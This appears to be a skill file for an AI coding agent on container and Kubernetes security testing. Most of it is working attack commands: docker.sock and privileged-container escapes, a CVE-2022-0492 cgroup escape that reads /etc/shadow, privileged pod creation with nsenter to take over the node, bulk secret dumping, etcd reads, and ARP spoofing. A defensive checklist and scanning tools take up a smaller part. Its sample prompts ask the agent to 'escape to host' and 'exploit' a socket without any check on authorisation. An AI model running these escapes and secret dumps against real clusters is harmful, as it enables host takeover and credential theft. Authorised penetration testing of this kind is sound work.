---
name: container-security-testing
description: Docker, Kubernetes, and container security testing - escape attacks, misconfigurations, secrets exposure, and supply chain vulnerabilities
---

# Container Security Testing Skill

Comprehensive container and orchestration security assessment covering Docker, Kubernetes, and container registries.

## Quick Reference

| Area | Focus |
|------|-------|
| Docker | Escape, privileged, socket mount, capabilities |
| Kubernetes | RBAC, secrets, network policies, pod security |
| Registry | Image scanning, supply chain, signing |
| Runtime | seccomp, AppArmor, SELinux |

---

# Docker Security Testing

## Container Enumeration

**Inside Container Detection**
```bash
# Check if inside container
cat /proc/1/cgroup | grep -i docker
ls -la /.dockerenv
hostname  # Random string = likely container
```

**Container Info**
```bash
# Environment variables (secrets!)
env | grep -iE "pass|key|secret|token|api"

# Mounted volumes
cat /proc/mounts
df -h

# Network info
ip addr
cat /etc/hosts
cat /etc/resolv.conf

# Capabilities
capsh --print
cat /proc/self/status | grep Cap
```

## Docker Escape Techniques

### Privileged Container Escape
```bash
# Check if privileged
cat /proc/self/status | grep CapEff
# CapEff: 0000003fffffffff = privileged

# Mount host filesystem
mkdir /mnt/host
mount /dev/sda1 /mnt/host
chroot /mnt/host

# Access host via /dev
ls /dev/sda*
```

### Docker Socket Mount Escape
```bash
# Check for socket
ls -la /var/run/docker.sock

# If socket accessible, create privileged container
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host ubuntu nsenter -t 1 -m -u -n -i bash

# List containers on host
docker -H unix:///var/run/docker.sock ps -a

# Read host files
docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/etc/shadow
```

### Capabilities Abuse
```bash
# CAP_SYS_ADMIN - mount filesystems
mount -t ext4 /dev/sda1 /mnt

# CAP_NET_ADMIN - ARP spoofing
arpspoof -i eth0 -t target gateway

# CAP_SYS_PTRACE - process injection
# Inject into host process

# CAP_DAC_READ_SEARCH - read any file
cat /etc/shadow
```

### cgroups Escape (CVE-2022-0492)
```bash
# Create cgroup and escape
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/output" >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output
```

## Docker Host Attacks

**Docker API Exposure**
```bash
# Check for exposed Docker API
curl http://target:2375/version
curl http://target:2376/version

# List containers
curl http://target:2375/containers/json

# Create privileged container
curl -X POST -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Privileged":true,"HostConfig":{"Binds":["/:/host"]}}' \
  http://target:2375/containers/create
```

**Registry Attacks**
```bash
# List repositories
curl http://registry:5000/v2/_catalog

# List tags
curl http://registry:5000/v2/[image]/tags/list

# Pull image manifests
curl http://registry:5000/v2/[image]/manifests/[tag]

# Download layers
curl http://registry:5000/v2/[image]/blobs/sha256:[hash] -o layer.tar
```

---

# Kubernetes Security Testing

## Cluster Enumeration

**From Compromised Pod**
```bash
# Service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# API server
APISERVER=https://kubernetes.default.svc
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# Check permissions
curl -s $APISERVER/api --header "Authorization: Bearer $TOKEN" --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

**kubectl Commands**
```bash
# Get everything
kubectl get all --all-namespaces

# Secrets
kubectl get secrets --all-namespaces
kubectl get secret [name] -o yaml

# Service accounts
kubectl get serviceaccounts --all-namespaces

# RBAC
kubectl get clusterroles
kubectl get clusterrolebindings
kubectl auth can-i --list
```

## Kubernetes Attacks

### Privilege Escalation via RBAC
```bash
# Check what you can do
kubectl auth can-i create pods
kubectl auth can-i get secrets
kubectl auth can-i create clusterrolebindings

# If can create pods, spawn privileged pod
kubectl apply -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: pwned
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: pwned
    image: alpine
    command: ["/bin/sh", "-c", "nsenter -t 1 -m -u -n -i bash"]
    securityContext:
      privileged: true
EOF
```

### Secrets Extraction
```bash
# Decode secrets
kubectl get secret [name] -o jsonpath='{.data}' | base64 -d

# Search all secrets
for secret in $(kubectl get secrets -o name); do
  echo "=== $secret ==="
  kubectl get $secret -o yaml
done
```

### Node Compromise
```bash
# If hostPID, hostNetwork, or privileged
kubectl run pwned --image=alpine --restart=Never \
  --overrides='{"spec":{"hostPID":true,"hostNetwork":true,"containers":[{"name":"pwned","image":"alpine","command":["nsenter","-t","1","-m","-u","-n","-i","bash"],"securityContext":{"privileged":true}}]}}'
```

### etcd Access
```bash
# If etcd exposed
etcdctl --endpoints=http://target:2379 get / --prefix --keys-only
etcdctl --endpoints=http://target:2379 get /registry/secrets/default/my-secret
```

---

# Image Security

## Image Scanning

**Trivy**
```bash
# Scan image for CVEs
trivy image nginx:latest
trivy image --severity HIGH,CRITICAL myapp:latest

# Scan filesystem
trivy fs /path/to/code

# Scan Kubernetes
trivy k8s --report summary cluster
```

**Grype**
```bash
grype nginx:latest
grype dir:/path/to/code
```

## Dockerfile Audit

**Security Issues to Check**
```dockerfile
# BAD: Running as root
USER root

# GOOD: Non-root user
USER appuser

# BAD: Latest tag
FROM nginx:latest

# GOOD: Specific version
FROM nginx:1.21.0

# BAD: Secrets in build
ENV API_KEY=secret123

# GOOD: Use secrets at runtime
# --mount=type=secret

# BAD: No health check
# GOOD:
HEALTHCHECK CMD curl -f http://localhost/ || exit 1
```

---

# Container Security Checklist

## Docker Host
- [ ] Docker daemon not exposed (2375/2376)
- [ ] TLS enabled for Docker API
- [ ] User namespaces enabled
- [ ] Content trust enabled (DOCKER_CONTENT_TRUST=1)
- [ ] No privileged containers
- [ ] Resource limits set
- [ ] Read-only root filesystem where possible

## Container Runtime
- [ ] No docker.sock mounts
- [ ] Minimal capabilities
- [ ] seccomp profile applied
- [ ] AppArmor/SELinux enabled
- [ ] No hostPID/hostNetwork
- [ ] Non-root user
- [ ] No sensitive env vars

## Kubernetes
- [ ] RBAC properly configured
- [ ] Pod Security Standards/Policies
- [ ] Network policies defined
- [ ] Secrets encrypted at rest
- [ ] etcd encrypted
- [ ] API server audit logging
- [ ] Service mesh for mTLS
- [ ] Admission controllers (OPA, Kyverno)

## Image Security
- [ ] Base images scanned
- [ ] No secrets in layers
- [ ] Minimal base image (distroless, alpine)
- [ ] Images signed
- [ ] Registry access controlled
- [ ] Regular vulnerability scanning

---

# Tools Reference

| Tool | Purpose |
|------|---------|
| trivy | Image/K8s vulnerability scanning |
| grype | Container image CVE scanner |
| kube-hunter | K8s penetration testing |
| kube-bench | CIS benchmark assessment |
| kubeaudit | K8s security audit |
| Falco | Runtime security monitoring |
| deepce | Docker enumeration |
| CDK | Container escape toolkit |

## Quick Install
```bash
# Trivy
curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh

# kube-hunter
pip install kube-hunter

# deepce
curl -sL https://github.com/stealthcopter/deepce/raw/main/deepce.sh -o deepce.sh
```

---

# Sample Prompts

```
claude "I'm inside a Docker container - help me escape to host"

claude "Audit this Kubernetes cluster for security misconfigurations"

claude "Check if this pod can access secrets it shouldn't"

claude "Scan this Docker image for vulnerabilities"

claude "I found Docker socket mounted - exploit it"
```
